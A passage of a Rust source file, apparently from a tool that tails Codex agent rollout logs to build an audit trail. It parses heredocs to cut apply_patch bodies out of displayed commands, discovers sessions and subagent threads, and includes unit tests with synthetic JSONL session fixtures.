    let rest = PATCH_TOOLS.iter().find_map(|t| script.strip_prefix(t))?;
    if !rest.starts_with(char::is_whitespace) {
        return None;
    }
    let rest = rest.trim_start();
    if let Some(arg) = rest.strip_prefix('\'') {
        let body = arg.strip_suffix('\'')?;
        return (!body.contains('\'')).then_some(body);
    }
    let op = rest.strip_prefix("<<")?;
    let (doc, line, body) = heredoc_head(op)?;
    if !doc.quoted || !line.trim().is_empty() {
        return None;
    }
    let (patch, after) = heredoc_body(body, &doc);
    (after.is_some_and(|a| a.trim().is_empty())).then_some(patch)
}

/// How a heredoc ends, read from the text after `<<` on its line.
struct Heredoc {
    /// The delimiter word, quotes removed.
    word: String,
    /// Some part of the delimiter quoted (`'EOF'`, `"EOF"`, `\EOF`,
    /// `E'O'F`): the body is taken as it is.
    quoted: bool,
    /// `<<-`: tabs before the closing line are ignored.
    dash: bool,
}

/// The heredoc that `op` (the text after `<<`) opens: its delimiter, the
/// rest of the operator line after the delimiter (more command text, such
/// as `&& rm -rf build` or `2>&1`), and the text after that line, where the
/// body starts. `None` when the delimiter is not certain (see
/// [`shell_word`]) or there is no next line.
fn heredoc_head(op: &str) -> Option<(Heredoc, &str, &str)> {
    let (line, body) = op.split_once('\n')?;
    let dash = line.starts_with('-');
    let line = line.strip_prefix('-').unwrap_or(line);
    let line = line.trim_start_matches([' ', '\t']);
    let (word, quoted, len) = shell_word(line)?;
    let doc = Heredoc { word, quoted, dash };
    Some((doc, &line[len..], body))
}

/// The shell word at the start of `s`: its text with quotes removed,
/// whether any part of it was quoted, and its length in `s`. The word ends
/// at whitespace or at one of `;&|<>()`. `None` when the word is empty or
/// not certain: an unclosed quote, a `\` at the end or before a newline, a
/// double-quoted part holding `\`, `$` or a backquote, or an expansion the
/// shell could run or rewrite (`$'`, `$"`, `$(`, `${`, a backquote).
fn shell_word(s: &str) -> Option<(String, bool, usize)> {
    let mut word = String::new();
    let mut quoted = false;
    let mut i = 0;
    while let Some(c) = s[i..].chars().next() {
        match c {
            c if c.is_whitespace() || ";&|<>()".contains(c) => break,
            '\'' | '"' => {
                let inner = &s[i + 1..];
                let close = inner.find(c)?;
                let part = &inner[..close];
                if c == '"' && part.contains(['\\', '$', '`']) {
                    return None;
                }
                word.push_str(part);
                quoted = true;
                i += 1 + close + 1;
            }
            '\\' => {
                let next = s[i + 1..].chars().next().filter(|&n| n != '\n')?;
                word.push(next);
                quoted = true;
                i += 1 + next.len_utf8();
            }
            '`' => return None,
            '$' if s[i + 1..].starts_with(['\'', '"', '(', '{']) => return None,
            c => {
                word.push(c);
                i += c.len_utf8();
            }
        }
    }
    (!word.is_empty()).then_some((word, quoted, i))
}

/// A heredoc body split at the line that ends it: the body, and the text
/// after that line (`None` when no line ends it). A closing line is the
/// delimiter alone, as the shell compares it: no trailing space or `\r` is
/// ignored. With an unquoted delimiter a line ending in `\` joins the next,
/// as the shell reads it.
fn heredoc_body<'a>(body: &'a str, doc: &Heredoc) -> (&'a str, Option<&'a str>) {
    let mut at = 0;
    let mut start = 0;
    let mut joined = String::new();
    for line in body.split_inclusive('\n') {
        let text = line.strip_suffix('\n').unwrap_or(line);
        if !doc.quoted && text.ends_with('\\') {
            joined.push_str(&text[..text.len() - 1]);
            at += line.len();
            continue;
        }
        joined.push_str(text);
        let closing = if doc.dash {
            joined.trim_start_matches('\t')
        } else {
            joined.as_str()
        };
        if closing == doc.word {
            return (&body[..start], Some(&body[at + line.len()..]));
        }
        joined.clear();
        at += line.len();
        start = at;
    }
    (body, None)
}

/// What stands for a patch cut out of a command.
const CUT: &str = " …";
/// What ends a command when the end of a patch in it is not certain: the
/// rest of the script is cut, and may hold commands.
pub const REST_NOT_SHOWN: &str = " … (rest of script not shown)";
/// Most patches cut from one script; past that the rest is not shown.
const MAX_CUTS: usize = 64;

/// A script that applies a patch and does more, as the audit trail shows
/// it: each patch is cut out and replaced by ` …`, so file content never
/// appears among commands (the patched files are listed as writes), and
/// every other part of the script stays. It fails closed: where the end of
/// a patch is not certain, everything from the patch on is cut and the text
/// ends with [`REST_NOT_SHOWN`], so a reader knows commands may be missing.
///
/// A patch starts at whichever comes first:
///
/// - `apply_patch <<` (a heredoc): the delimiter is the first shell word
///   after `<<` or `<<-`, quotes removed (see [`shell_word`]). The rest of
///   that line is command text and stays; the body lines are cut up to the
///   closing line (see [`heredoc_body`]); what follows stays.
/// - `apply_patch <<<` (a here-string): only its word is cut.
/// - A patch line (`*** Begin Patch`, `*** Add File: ` and the like)
///   anywhere, as in a quoted argument: cut from there (and an opening quote
///   just before it) to the first line that starts with `*** End Patch`
///   followed by a quote, a blank or the end, and the quote after it.
fn cut_patches(script: &str) -> String {
    let mut out = String::new();
    let mut rest = script.to_string();
    for _ in 0..MAX_CUTS {
        let Some(cut) = patch_cut(&rest) else {
            out.push_str(&rest);
            return out;
        };
        out.push_str(rest[..cut.before].trim_end());
        match cut.keep {
            Some(keep) => {
                out.push_str(CUT);
                rest = keep;
            }
            None => {
                out.push_str(REST_NOT_SHOWN);
                return out;
            }
        }
    }
    if patch_cut(&rest).is_some() {
        out.push_str(REST_NOT_SHOWN);
    } else {
        out.push_str(&rest);
    }
    out
}

/// One patch found in a script. See [`cut_patches`].
struct PatchCut {
    /// Where the text kept before the patch ends.
    before: usize,
    /// The text after the patch, to keep and search on; `None` when the
    /// patch's end is not certain.
    keep: Option<String>,
}

/// The first patch in `s`. See [`cut_patches`].
fn patch_cut(s: &str) -> Option<PatchCut> {
    // `apply_patch <<`, at the `<<`.
    let redirect = PATCH_TOOLS
        .iter()
        .flat_map(|t| s.match_indices(t))
        .filter_map(|(i, m)| {
            let after = &s[i + m.len()..];
            let gap = after.len() - after.trim_start_matches([' ', '\t']).len();
            after[gap..].starts_with("<<").then_some(i + m.len() + gap)
        })
        .min();
    let marker = [
        "*** Begin Patch",
        "*** Add File: ",
        "*** Update File: ",
        "*** Delete File: ",
    ]
    .iter()
    .filter_map(|m| s.find(m))
    .min();
    match (redirect, marker) {
        (Some(r), Some(m)) if m < r => Some(marker_cut(s, m)),
        (Some(r), _) => Some(redirect_cut(s, r)),
        (None, Some(m)) => Some(marker_cut(s, m)),
        (None, None) => None,
    }
}

/// The patch fed through `<<` or `<<<` at `at`.
fn redirect_cut(s: &str, at: usize) -> PatchCut {
    let unsure = PatchCut {
        before: at,
        keep: None,
    };
    if let Some(arg) = s[at..].strip_prefix("<<<") {
        let arg = arg.trim_start_matches([' ', '\t']);
        return match shell_word(arg) {
            Some((_, _, len)) => PatchCut {
                before: at,
                keep: Some(arg[len..].to_string()),
            },
            None => unsure,
        };
    }
    let Some((doc, line, body)) = heredoc_head(&s[at + 2..]) else {
        return unsure;
    };
    match heredoc_body(body, &doc) {
        (_, Some(after)) => PatchCut {
            before: at,
            keep: Some(format!("{line}\n{after}")),
        },
        (_, None) => unsure,
    }
}

/// The patch whose first line is at `at`, as a quoted argument or bare.
fn marker_cut(s: &str, at: usize) -> PatchCut {
    const END: &str = "*** End Patch";
    let head = s[..at].trim_end();
    let before = head.strip_suffix(['\'', '"']).unwrap_or(head).len();
    let mut from = at;
    while let Some(i) = s[from..].find(END) {
        let e = from + i;
        let after = &s[e + END.len()..];
        let line_start = s[..e].ends_with('\n');
        let ends = after
            .chars()
            .next()
            .is_none_or(|c| c == '\'' || c == '"' || c.is_whitespace());
        if line_start && ends {
            let quote = usize::from(after.starts_with(['\'', '"']));
            return PatchCut {
                before,
                keep: Some(after[quote..].to_string()),
            };
        }
        from = e + END.len();
    }
    PatchCut { before, keep: None }
}

/// `lib.rs`, or `lib.rs +2` for three files.
fn file_list(files: &[&str]) -> String {
    match files {
        [] => String::new(),
        [one] => base(one),
        [first, rest @ ..] => format!("{} +{}", base(first), rest.len()),
    }
}

fn base(path: &str) -> String {
    path.trim().rsplit('/').next().unwrap_or(path).to_string()
}

/// First string value of a JSON object (a call's main argument, usually).
fn first_string(v: &Value) -> String {
    v.as_object()
        .and_then(|m| m.values().find_map(|v| v.as_str().map(str::to_string)))
        .unwrap_or_default()
}

/// Text of a tool output: a string, or the text parts of a content list.
fn output_text(v: &Value) -> String {
    match v {
        Value::String(s) => s.clone(),
        Value::Array(items) => items
            .iter()
            .filter_map(|b| b["text"].as_str())
            .collect::<Vec<_>>()
            .join(" "),
        _ => String::new(),
    }
}

// ---------------------------------------------------------------- discovery

/// Session metadata from the first line of a rollout file.
#[derive(Clone, Default)]
struct Meta {
    thread_id: String,
    /// Thread that spawned this one, for a subagent.
    parent: Option<String>,
    /// Internal or subagent thread: not listed as a session of its own.
    hidden: bool,
    ts: Option<i64>,
    role: String,
    nickname: String,
    agent_path: String,
    project: String,
}

fn parse_meta(line: &str) -> Option<Meta> {
    let v: Value = serde_json::from_str(line).ok()?;
    if v["type"] == "session_meta" {
        let p = &v["payload"];
        let spawn = &p["source"]["subagent"]["thread_spawn"];
        let pick = |keys: &[&str]| {
            keys.iter()
                .find_map(|k| p[*k].as_str().or(spawn[*k].as_str()))
                .unwrap_or("")
                .to_string()
        };
        let parent = Some(pick(&["parent_thread_id"])).filter(|s| !s.is_empty());
        let source = &p["source"];
        Some(Meta {
            thread_id: p["id"].as_str()?.to_string(),
            hidden: parent.is_some()
                || !source["subagent"].is_null()
                || !source["internal"].is_null()
                || p["thread_source"].as_str().is_some_and(|s| s != "user"),
            parent,
            ts: p["timestamp"]
                .as_str()
                .or(v["timestamp"].as_str())
                .and_then(parse_ts),
            role: pick(&["agent_role", "agent_type"]),
            nickname: pick(&["agent_nickname"]),
            agent_path: pick(&["agent_path"]),
            project: p["cwd"].as_str().map(base).unwrap_or_default(),
        })
    } else if v.get("type").is_none() && v.get("instructions").is_some() {
        // Legacy header: no cwd, but often the git remote.
        let repo = v["git"]["repository_url"].as_str().unwrap_or("");
        Some(Meta {
            thread_id: v["id"].as_str()?.to_string(),
            ts: v["timestamp"].as_str().and_then(parse_ts),
            project: base(repo).trim_end_matches(".git").to_string(),
            ..Meta::default()
        })
    } else {
        None
    }
}

/// True when `path` is a Codex rollout file: by its name, or by its first line.
pub fn is_rollout(path: &Path) -> bool {
    let name = path
        .file_name()
        .map(|n| n.to_string_lossy())
        .unwrap_or_default();
    if name.ends_with(".jsonl.zst") || (name.starts_with("rollout-") && name.ends_with(".jsonl")) {
        return true;
    }
    first_line(path).and_then(|l| parse_meta(&l)).is_some()
}

/// Rollout files under `sessions/YYYY/MM/DD`, in day directories on or after
/// `from` (`YYYY/MM/DD`; empty for all).
fn rollout_files(sessions: &Path, from: &str) -> Vec<PathBuf> {
    let dirs = |p: &Path| -> Vec<PathBuf> {
        let mut v: Vec<PathBuf> = fs::read_dir(p)
            .into_iter()
            .flatten()
            .flatten()
            .map(|e| e.path())
            .filter(|p| p.is_dir())
            .collect();
        v.sort();
        v
    };
    let mut out = Vec::new();
    for year in dirs(sessions) {
        for month in dirs(&year) {
            for day in dirs(&month) {
                let date = day
                    .strip_prefix(sessions)
                    .map(|d| d.to_string_lossy().replace('\\', "/"))
                    .unwrap_or_default();
                if date.as_str() < from {
                    continue;
                }
                for entry in fs::read_dir(&day).into_iter().flatten().flatten() {
                    let path = entry.path();
                    let name = entry.file_name();
                    let name = name.to_string_lossy();
                    if name.starts_with("rollout-")
                        && (name.ends_with(".jsonl") || name.ends_with(".jsonl.zst"))
                    {
                        out.push(path);
                    }
                }
            }
        }
    }
    out
}

fn codex_home() -> Option<PathBuf> {
    match std::env::var_os("CODEX_HOME") {
        Some(h) if !h.is_empty() => Some(PathBuf::from(h)),
        _ => std::env::var_os("HOME").map(|h| PathBuf::from(h).join(".codex")),
    }
}

/// All Codex sessions on this machine, most recent first.
pub fn sessions() -> Vec<SessionInfo> {
    codex_home().map(|h| sessions_in(&h)).unwrap_or_default()
}

fn sessions_in(home: &Path) -> Vec<SessionInfo> {
    let mut files: Vec<(PathBuf, i64)> = rollout_files(&home.join("sessions"), "")
        .into_iter()
        .map(|p| {
            let mtime = fs::metadata(&p)
                .and_then(|m| m.modified())
                .ok()
                .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
                .map(|d| d.as_millis() as i64)
                .unwrap_or(0);
            (p, mtime)
        })
        .collect();
    files.sort_by_key(|f| std::cmp::Reverse(f.1));
    files.truncate(1000);
    let metas: Vec<Option<Meta>> = files
        .iter()
        .map(|(p, _)| first_line(p).and_then(|l| parse_meta(&l)))
        .collect();
    // Subagents count toward the top-level thread they descend from.
    let parent: HashMap<&str, &str> = metas
        .iter()
        .flatten()
        .filter_map(|m| Some((m.thread_id.as_str(), m.parent.as_deref()?)))
        .collect();
    let mut agents: HashMap<&str, usize> = HashMap::new();
    for m in metas.iter().flatten().filter(|m| m.parent.is_some()) {
        let mut top = m.thread_id.as_str();
        for _ in 0..32 {
            match parent.get(top) {
                Some(p) => top = p,
                None => break,
            }
        }
        *agents.entry(top).or_default() += 1;
    }
    let names = thread_names(home);
    files
        .iter()
        .zip(&metas)
        .filter(|(_, m)| !m.as_ref().is_some_and(|m| m.hidden))
        .take(200)
        .map(|((path, mtime_ms), m)| {
            let id = m.as_ref().map(|m| m.thread_id.as_str()).unwrap_or("");
            SessionInfo {
                path: path.clone(),
                project: m
                    .as_ref()
                    .map(|m| m.project.clone())
                    .filter(|p| !p.is_empty())
                    .unwrap_or_else(|| TOOL.to_string()),
                title: names.get(id).cloned().unwrap_or_default(),
                mtime_ms: *mtime_ms,
                agents: agents.get(id).copied().unwrap_or(0),
                tool: TOOL,
            }
        })
        .collect()
}

/// Thread titles from `session_index.jsonl` (`{id, thread_name, updated_at}`
/// lines, appended on rename; the last one wins).
fn thread_names(home: &Path) -> HashMap<String, String> {
    let text = fs::read_to_string(home.join("session_index.jsonl")).unwrap_or_default();
    text.lines()
        .filter_map(|l| serde_json::from_str::<Value>(l).ok())
        .filter_map(|v| {
            Some((
                v["id"].as_str()?.to_string(),
                v["thread_name"].as_str()?.to_string(),
            ))
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    /// A scratch `CODEX_HOME`, removed on drop.
    struct Scratch(PathBuf);

    impl Scratch {
        fn new(name: &str) -> Self {
            let dir = std::env::temp_dir()
                .join(format!("neonhive-codex-test-{}-{name}", std::process::id()));
            let _ = fs::remove_dir_all(&dir);
            fs::create_dir_all(dir.join("sessions/2026/01/01")).unwrap();
            Self(dir)
        }
        fn path(&self, file: &str) -> PathBuf {
            self.0.join("sessions/2026/01/01").join(file)
        }
        fn append(&self, file: &str, text: &str) {
            let mut f = fs::OpenOptions::new()
                .create(true)
                .append(true)
                .open(self.path(file))
                .unwrap();
            f.write_all(text.as_bytes()).unwrap();
        }
        fn lines(&self, file: &str, lines: &[String]) {
            for l in lines {
                self.append(file, &format!("{l}\n"));
            }
        }
    }

    impl Drop for Scratch {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.0);
        }
    }

    const ROOT_FILE: &str = "rollout-2026-01-01T00-00-00-t-root.jsonl";

    fn env(sec: u32, kind: &str, payload: &str) -> String {
        format!(
            r#"{{"timestamp":"2026-01-01T00:00:{sec:02}.000Z","type":"{kind}","payload":{payload}}}"#
        )
    }

    fn meta(id: &str, extra: &str) -> String {
        env(
            0,
            "session_meta",
            &format!(
                r#"{{"id":"{id}","session_id":"s","timestamp":"2026-01-01T00:00:00.000Z","cwd":"/work/proj","source":"cli","thread_source":"user"{extra}}}"#
            ),
        )
    }

    fn item(sec: u32, item: &str) -> String {
        env(
            sec,
            "event_msg",
            &format!(r#"{{"type":"item_completed","thread_id":"t","turn_id":"u","item":{item}}}"#),
        )
    }

    fn tokens(sec: u32, input: u64, cached: u64, output: u64) -> String {
        let u = format!(
            r#"{{"input_tokens":{input},"cached_input_tokens":{cached},"output_tokens":{output},"reasoning_output_tokens":0,"total_tokens":0}}"#
        );
        env(
            sec,
            "event_msg",
            &format!(
                r#"{{"type":"token_count","info":{{"total_token_usage":{u},"last_token_usage":{u}}}}}"#
            ),
        )
    }

    fn assistant(sec: u32, text: &str) -> String {
        env(
            sec,
            "response_item",
            &format!(
                r#"{{"type":"message","role":"assistant","content":[{{"type":"output_text","text":"{text}"}}]}}"#
            ),
        )
    }

    fn kinds(events: &[Event]) -> Vec<String> {
        events
            .iter()
            .map(|e| match &e.kind {
                Kind::Spawn {
                    id,
                    parent,
                    agent_type,
                    label,
                } => format!("spawn {id}<{parent} {agent_type} {label}"),
                Kind::Finish { id, ok, .. } => format!("finish {id} {ok}"),
                Kind::Message { from, to, summary } => format!("msg {from}>{to} {summary}"),
                Kind::Tool {
                    agent,
                    tool,
                    detail,
                    ..
                } => format!("tool {agent} {tool} {detail}"),
                Kind::ToolError { agent } => format!("error {agent}"),
                Kind::Usage { agent, tokens, .. } => format!("usage {agent} {}", tokens.fresh()),
                Kind::Text { agent, text } => format!("text {agent} {text}"),
                Kind::Prompt { agent, text } => format!("prompt {agent} {text}"),
            })
            .collect()
    }

    #[test]
    fn reads_paginated_envelope_session() {
        let s = Scratch::new("paginated");
        s.lines(
            ROOT_FILE,
            &[
                meta("t-root", ""),
                env(1, "turn_context", r#"{"model":"gpt-x","cwd":"/work/proj"}"#),
                // Injected context is a user item too: never a prompt.
                env(1, "response_item", r#"{"type":"message","role":"user","content":[{"type":"input_text","text":"<environment_context>x</environment_context>"}]}"#),
                item(1, r#"{"type":"UserMessage","id":"m1","content":[{"type":"text","text":"Fix the bug","text_elements":[]}]}"#),
                assistant(2, "Looking"),
                // A code-mode script that ran commands and a patch: those are
                // shown, the script itself is not.
                env(3, "response_item", r#"{"type":"custom_tool_call","name":"exec","call_id":"c1","input":"const r = await run('cargo test');"}"#),
                item(4, r#"{"type":"CommandExecution","id":"exec-1","command":["/bin/zsh","-lc","cargo test"],"cwd":"/work/proj","parsed_cmd":[{"type":"unknown","cmd":"cargo test"}],"status":"failed","exit_code":101}"#),
                item(4, r#"{"type":"CommandExecution","id":"exec-2","command":["/bin/zsh","-lc","sed -n 1,5p src/lib.rs"],"cwd":"/work/proj","parsed_cmd":[{"type":"read","cmd":"sed","name":"lib.rs","path":"src/lib.rs"}],"status":"completed","exit_code":0}"#),
                item(4, r#"{"type":"FileChange","id":"exec-3","changes":{"/work/proj/src/a.rs":{"type":"update"},"/work/proj/src/b.rs":{"type":"add"}},"status":"completed"}"#),
                env(5, "response_item", r#"{"type":"custom_tool_call_output","call_id":"c1","output":[{"type":"input_text","text":"Script completed"}]}"#),
                // A script with no tool activity is shown itself, at its call time.
                env(6, "response_item", r#"{"type":"custom_tool_call","name":"exec","call_id":"c2","input":"\n  text('hi');"}"#),
                env(7, "response_item", r#"{"type":"custom_tool_call_output","call_id":"c2","output":"Script failed"}"#),
                // A direct MCP call and its item: one tool call, plus the failure.
                env(8, "response_item", r#"{"type":"function_call","name":"js","namespace":"mcp__repl","call_id":"call_9","arguments":"{\"code\":\"1+1\"}"}"#),
                item(9, r#"{"type":"McpToolCall","id":"call_9","server":"repl","tool":"js","arguments":{"code":"1+1"},"status":"completed","result":{"content":[],"isError":true}}"#),
                item(9, r#"{"type":"Extension","id":"exec-4","kind":"web.search","query":"rust zstd","status":"completed","failure":null}"#),
                item(9, r#"{"type":"Reasoning","id":"rs_1","summary_text":[],"raw_content":[]}"#),
                item(9, r#"{"type":"AgentMessage","id":"m2","content":[{"type":"text","text":"Looking"}],"phase":"commentary"}"#),
                tokens(10, 1000, 800, 50),
                // The same total again (a rate-limit update): nothing new.
                tokens(10, 1000, 800, 50),
                tokens(11, 1500, 1200, 80),
                // The top-level agent waits for the human; it never finishes.
                env(12, "event_msg", r#"{"type":"task_complete","turn_id":"u"}"#),
            ],
        );
        let mut src = CodexSource::open(&s.path(ROOT_FILE));
        let events = src.poll();
        assert_eq!(
            kinds(&events),
            vec![
                "prompt main Fix the bug",
                "text main Looking",
                "tool main shell cargo test",
                "error main",
                "tool main read lib.rs",
                "tool main apply_patch a.rs +1",
                "tool main exec text('hi');",
                "error main",
                "tool main mcp__repl.js 1+1",
                "error main",
                "tool main web_search rust zstd",
                "usage main 250",
                "usage main 130",
            ]
        );
        let first = events.iter().find_map(|e| match &e.kind {
            Kind::Usage { tokens, model, .. } => Some((*tokens, model.as_str())),
            _ => None,
        });
        let want = Tokens {
            input: 200,
            output: 50,
            cache_read: 800,
            ..Tokens::default()
        };
        assert_eq!(first, Some((want, "gpt-x")));
        assert!(src.poll().is_empty(), "second poll must not repeat history");
    }

    #[test]
    fn reads_legacy_envelope_session() {
        // History mode "legacy": what the user typed is an event, tool
        // activity is only the model's calls.
        let s = Scratch::new("legacy-envelope");
        s.lines(
            ROOT_FILE,
            &[
                meta("t-root", ""),
                env(1, "event_msg", r#"{"type":"user_message","message":"Add a test"}"#),
                env(1, "response_item", r#"{"type":"message","role":"user","content":[{"type":"input_text","text":"Add a test"}]}"#),
                env(2, "response_item", r#"{"type":"function_call","name":"shell","call_id":"a","arguments":"{\"command\":[\"bash\",\"-lc\",\"ls -la\"]}"}"#),
                env(3, "response_item", r#"{"type":"local_shell_call","call_id":"b","status":"completed","action":{"type":"exec","command":["apply_patch","*** Begin Patch\n*** Update File: src/x.rs\n*** End Patch"]}}"#),
                env(4, "response_item", r#"{"type":"web_search_call","status":"completed","action":{"type":"search","query":"ratatui"}}"#),
                env(5, "response_item", r#"{"type":"custom_tool_call","name":"apply_patch","call_id":"c","input":"*** Begin Patch\n*** Add File: a/new.rs\n*** End Patch"}"#),
                env(6, "event_msg", r#"{"type":"agent_message","message":"Done"}"#),
            ],
        );
        let got = kinds(&CodexSource::open(&s.path(ROOT_FILE)).poll());
        assert_eq!(
            got,
            vec![
                "prompt main Add a test",
                "tool main shell ls -la",
                "tool main apply_patch x.rs",
                "tool main web_search ratatui",
                "tool main apply_patch new.rs",
            ]
        );
    }

    #[test]
    fn reads_legacy_bare_session() {
        let s = Scratch::new("legacy-bare");
        let file = "rollout-2025-08-30T00-00-00-t-old.jsonl";
        let lines: Vec<String> = [
            r#"{"id":"t-old","timestamp":"2025-08-30T00:00:05.000Z","instructions":null,"git":{"repository_url":"git@example.com:me/proj.git"}}"#,
            r#"{"record_type":"state"}"#,
            r#"{"type":"message","id":null,"role":"user","content":[{"type":"input_text","text":"<environment_context>x</environment_context>"}]}"#,
            r#"{"type":"message","id":null,"role":"user","content":[{"type":"input_text","text":"Speed it up"}]}"#,
            r#"{"type":"reasoning","id":"r","summary":[],"content":null,"encrypted_content":"x"}"#,
            r#"{"type":"function_call","name":"shell","call_id":"a","arguments":"{\"command\":[\"bash\",\"-lc\",\"make\"]}"}"#,
            r#"{"type":"function_call_output","call_id":"a","output":"{\"output\":\"\",\"metadata\":{\"exit_code\":2,\"duration_seconds\":0.1}}"}"#,
            r#"{"type":"function_call","name":"shell","call_id":"b","arguments":"{\"command\":[\"apply_patch\",\"*** Begin Patch\\n*** Update File: src/m.rs\\n*** End Patch\"]}"}"#,
            r#"{"type":"function_call_output","call_id":"b","output":"{\"output\":\"Done\",\"metadata\":{\"exit_code\":0}}"}"#,
            r#"{"type":"function_call","name":"update_plan","call_id":"c","arguments":"{\"plan\":[]}"}"#,
            r#"{"type":"function_call_output","call_id":"c","output":"Plan updated"}"#,
            r#"{"type":"message","id":"m","role":"assistant","content":[{"type":"output_text","text":"Done"}]}"#,
        ]
        .map(String::from)
        .to_vec();
        s.lines(file, &lines);
        let events = CodexSource::open(&s.path(file)).poll();
        assert_eq!(
            kinds(&events),
            vec![
                "prompt main Speed it up",
                "tool main shell make",
                "error main",
                "tool main apply_patch m.rs",
                "tool main update_plan ",
                "text main Done",
            ]
        );
        // Lines have no time of their own: everything sits at the header time.
        let t0 = parse_ts("2025-08-30T00:00:05.000Z").unwrap();
        assert!(events.iter().all(|e| e.ts == t0));
    }

    #[test]
    fn skips_malformed_lines_and_tails_partial_lines() {
        let s = Scratch::new("tail");
        s.lines(
            ROOT_FILE,
            &[
                meta("t-root", ""),
                "not json".into(),
                "[1,2,3]".into(),
                r#"{"type":"event_msg","payload":"not an object"}"#.into(),
                env(1, "event_msg", r#"{"type":"token_count","info":null}"#),
                env(1, "event_msg", r#"{"type":"token_count","info":{"total_token_usage":"x"}}"#),
                env(1, "event_msg", r#"{"type":"item_completed","item":{"type":"CommandExecution"}}"#),
                env(1, "response_item", r#"{"type":"function_call","name":"shell","arguments":"not json"}"#),
                r#"{"timestamp":"garbage","type":"response_item","payload":{"type":"message","role":"assistant","content":[{"type":"output_text","text":"still here"}]}}"#.into(),
                env(2, "something_new", r#"{"type":"x"}"#),
            ],
        );
        let mut src = CodexSource::open(&s.path(ROOT_FILE));
        assert_eq!(
            kinds(&src.poll()),
            vec![
                "tool main shell ",
                "tool main shell ",
                "text main still here"
            ]
        );
        let line = assistant(3, "hello") + "\n";
        let (head, tail) = line.split_at(30);
        s.append(ROOT_FILE, head);
        assert!(src.poll().is_empty(), "half a line is not an event yet");
        s.append(ROOT_FILE, tail);
        assert_eq!(kinds(&src.poll()), vec!["text main hello"]);
        assert!(src.poll().is_empty());
    }

    #[test]
    fn poll_to_end_counts_a_last_line_without_newline() {
        let s = Scratch::new("to-end");
        s.lines(ROOT_FILE, &[meta("t-root", "")]);
        s.append(ROOT_FILE, &assistant(3, "hello"));
        assert!(CodexSource::open(&s.path(ROOT_FILE)).poll().is_empty());
        assert_eq!(
            kinds(&CodexSource::open(&s.path(ROOT_FILE)).poll_to_end()),
            vec!["text main hello"]
        );
    }

    #[test]
    fn poll_after_poll_to_end_tails_again() {
        let s = Scratch::new("to-end-then-tail");
        s.lines(ROOT_FILE, &[meta("t-root", "")]);
        let mut src = CodexSource::open(&s.path(ROOT_FILE));
        assert!(src.poll_to_end().is_empty());
        let line = assistant(3, "hello") + "\n";
        let (head, tail) = line.split_at(30);
        s.append(ROOT_FILE, head);
        assert!(src.poll().is_empty(), "half a line is not an event yet");
        s.append(ROOT_FILE, tail);
        assert_eq!(kinds(&src.poll()), vec!["text main hello"]);
    }

    #[test]
    fn token_totals_that_go_down_fall_back_to_the_last_response() {
        let s = Scratch::new("reset");
        s.lines(
            ROOT_FILE,
            &[
                meta("t-root", ""),
                tokens(1, 1000, 0, 100),
                tokens(2, 10, 0, 5),
                tokens(3, u64::MAX, u64::MAX, 5),
            ],
        );
        let got = kinds(&CodexSource::open(&s.path(ROOT_FILE)).poll());
        assert_eq!(
            got,
            vec!["usage main 1100", "usage main 15", "usage main 0"]
        );
    }

    #[test]
    fn reads_compressed_rollout_once() {
        let s = Scratch::new("zst");
        let text = format!("{}\n{}\n", meta("t-root", ""), assistant(1, "packed"));
        let packed = ruzstd::encoding::compress_to_vec(
            text.as_bytes(),
            ruzstd::encoding::CompressionLevel::Fastest,
        );
        let file = "rollout-2026-01-01T00-00-00-t-root.jsonl.zst";
        fs::write(s.path(file), packed).unwrap();
        assert!(is_rollout(&s.path(file)));
        assert_eq!(first_line(&s.path(file)), Some(meta("t-root", "")));
        let mut src = CodexSource::open(&s.path(file));
        assert_eq!(kinds(&src.poll()), vec!["text main packed"]);
        assert!(src.poll().is_empty());
        // Not zstd at all: nothing, and no panic.
        fs::write(s.path("rollout-bad.jsonl.zst"), b"garbage").unwrap();
        assert!(CodexSource::open(&s.path("rollout-bad.jsonl.zst"))
            .poll()
            .is_empty());
    }

    #[test]
    fn subagent_threads_become_spawns_with_their_parents() {
        let s = Scratch::new("subagents");
        let note = r#"{"author":"/root","recipient":"/root/worker","other_recipients":[],"content":"Map the parser","trigger_turn":true}"#;
        s.lines(
            ROOT_FILE,
            &[
                meta("t-root", ""),
                env(1, "inter_agent_communication", note),
            ],
        );
        // A child, named by the top-level parent field. The message is in its
        // file too, and counts once.
        s.lines(
            "rollout-2026-01-01T00-00-02-t-kid.jsonl",
            &[
                meta(
                    "t-kid",
                    r#","parent_thread_id":"t-root","agent_nickname":"Ada","agent_role":"explorer","agent_path":"/root/worker""#,
                )
                .replace(r#""thread_source":"user""#, r#""thread_source":"subagent""#),
                env(3, "inter_agent_communication", note),
                env(3, "response_item", r#"{"type":"function_call","name":"shell","call_id":"a","arguments":"{\"command\":[\"bash\",\"-lc\",\"ls\"]}"}"#),
                env(4, "event_msg", r#"{"type":"task_complete","turn_id":"u"}"#),
            ],
        );
        // A grandchild, named only by its source, found before its parent
        // would be if files were read in another order.
        s.lines(
            "rollout-2026-01-01T00-00-01-t-grand.jsonl",
            &[
                meta("t-grand", "").replace(
                    r#""source":"cli""#,
                    r#""source":{"subagent":{"thread_spawn":{"parent_thread_id":"t-kid","depth":2,"agent_path":"/root/worker/sub","agent_nickname":null,"agent_role":null}}}"#,
                ),
                env(6, "event_msg", r#"{"type":"turn_aborted","reason":"interrupted"}"#),
            ],
        );
        // An unrelated session, and a file still empty.
        s.lines(
            "rollout-2026-01-01T00-00-09-t-other.jsonl",
            &[meta("t-other", "")],
        );
        s.append("rollout-2026-01-01T00-00-10-t-empty.jsonl", "");

        let mut src = CodexSource::open(&s.path(ROOT_FILE));
        assert_eq!(
            kinds(&src.poll()),
            vec![
                "spawn t-kid<main explorer Ada",
                "spawn t-grand<t-kid agent /root/worker/sub",
                "msg main>t-kid Map the parser",
                "tool t-kid shell ls",
                "finish t-kid true",
                "finish t-grand false",
            ]
        );
        // A subagent that starts later, even on another day, is found on a
        // later scan.
        fs::create_dir_all(s.0.join("sessions/2026/01/02")).unwrap();
        fs::write(
            s.0.join("sessions/2026/01/02/rollout-2026-01-02T00-00-00-t-late.jsonl"),
            meta("t-late", r#","parent_thread_id":"t-root""#) + "\n",
        )
        .unwrap();
        let mut later = Vec::new();
        for _ in 0..SCAN_EVERY {
            later.extend(src.poll());
        }
        assert_eq!(kinds(&later), vec!["spawn t-late<main agent "]);
    }

    #[test]
    fn lists_sessions_with_titles_and_subagent_counts() {
        let s = Scratch::new("discovery");
